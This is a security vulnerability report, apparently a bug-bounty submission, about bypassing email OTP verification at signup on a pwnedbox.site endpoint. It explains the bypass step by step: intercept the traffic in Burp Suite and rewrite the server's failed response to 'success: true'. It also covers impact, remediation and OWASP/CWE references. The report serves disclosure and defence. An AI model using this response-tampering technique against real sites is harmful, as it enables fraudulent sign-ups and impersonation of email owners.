## Title
**OTP Verification Bypass in Signup Process Allows Account Registration Without a Valid OTP**

**Severity:** High

## Description

**Affected URL:** https://hub.pwnedbox.site/  
**Affected Endpoint:** `POST /api/verify/confirm`  
**Affected Functionality:** Signup / Email OTP Verification

A security vulnerability was identified in the email OTP verification functionality during the signup process.

The application is expected to validate the OTP submitted by a user before allowing the email address to be verified and the signup process to proceed.

However, during testing, submitting an incorrect OTP (`111111`) initially returned an unsuccessful verification response:

```json
{
  "success": false,
  "message": "The verification code you entered is incorrect or has expired."
}
```

After modifying the verification response to:

```json
{
  "success": true
}
```

the application accepted the verification as successful and allowed the signup process to proceed with incorrect OTP.

This indicates a potential client-side OTP verification bypass if the application relies on the client-controlled verification response rather than independently validating the OTP on the server.

Consequently, an attacker could potentially register an account using an email address without possessing or verifying access to that email account.

## Steps to Reproduce

1. Navigate to https://hub.pwnedbox.site/.

2. Start the signup process using an email address.

3. Proceed to the email OTP verification step.

4. Enter an incorrect OTP, for example:

   `111111`

5. Intercept the verification request using Burp Suite.

6. Observe the following request:

   **Request:**

   ```http
   POST /api/verify/confirm HTTP/2
   Host: hackers.pwnedbox.site
   Content-Type: application/json

   {
     "email": "karan@gmail.com",
     "code": "111111"
   }
   ```

7. Observe the original server response:

   ```json
   {
     "success": false,
     "message": "The verification code you entered is incorrect or has expired."
   }
   ```

8. In a controlled test environment, modify the verification response to:

   ```json
   {
     "success": true
   }
   ```

9. Forward the modified response to the application.

10. Observe that the application treats the email verification as successful and allows the signup process to continue.

11. Complete the signup process and verify whether the account is actually created and the email address is marked as verified on the server.

## POC (Proof of Concept)

### 1. OTP Verification Request with an Incorrect OTP

```http
POST /api/verify/confirm HTTP/2
Host: hackers.pwnedbox.site
Content-Type: application/json

{"email":"karan@gmail.com","code":"111111"}
```

### 2. Original Server Response

```http
HTTP/2 200 OK
Content-Type: application/json

{
  "success": false,
  "message": "The verification code you entered is incorrect or has expired."
}
```

### 3. Modified Verification Response

```http
HTTP/2 200 OK
Content-Type: application/json

{
  "success": true
}
```

### 4. Evidence

**Screenshot **

<img width="1917" height="1078" alt="Screenshot 2026-12-01 113820" src="https://github.com/user-attachments/assets/6539b9ac-2338-4e38-971a-9fe16e6b7cbf" />
<img width="1906" height="975" alt="Screenshot 2026-12-01 113406" src="https://github.com/user-attachments/assets/cdfa3d30-0f9d-4c8f-8aa3-0d50e4fe7a5c" />
<img width="1917" height="978" alt="Screenshot 2026-12-01 113315" src="https://github.com/user-attachments/assets/8e081571-279b-4c2f-822f-de07da34e946" />


**Video Proof of Concept:**

```http

https://drive.google.com/file/d/16RG9W6XM5tNuYALF1PL6aYmSL7-bP-0b/view?usp=sharing

```

## Impact

Successful exploitation of this vulnerability could allow attackers to bypass email OTP verification during account registration.

Potential security consequences include:

- **Email Verification Bypass:** Register accounts without proving ownership of the associated email address.
- **Unauthorized Account Registration:** Create accounts using email addresses belonging to other individuals.
- **Email Address Impersonation:** Potentially impersonate legitimate email owners within the application.
- **Account Integrity Issues:** Undermine the application's email-based identity verification mechanism.
- **Abuse of Signup Functionality:** Facilitate fraudulent registrations and potentially bypass security controls that depend on verified email ownership.
- **Downstream Account Security Risks:** Potentially affect password recovery, notifications, and other email-dependent functionality if those features trust the bypassed verification status.

**Severity: High**

The vulnerability compromises the integrity of the signup and email verification process. Its severity may increase depending on the privileges and sensitive functionality available to newly registered accounts.

## Remediation

1. Perform OTP validation exclusively on the server side.
2. Never trust client-controlled responses or JavaScript variables to determine whether an email address has been verified.
3. Maintain email verification status in a server-side database.
4. Mark an email address as verified only after successful validation of the correct OTP.
5. Bind each OTP to its corresponding email address and signup session.
6. Implement OTP expiration and single-use enforcement.

## References

- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- OWASP Forgot Password Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html
- CWE-602 – Client-Side Enforcement of Server-Side Security: https://cwe.mitre.org/data/definitions/602.html
- CWE-287 – Improper Authentication: https://cwe.mitre.org/data/definitions/287.html
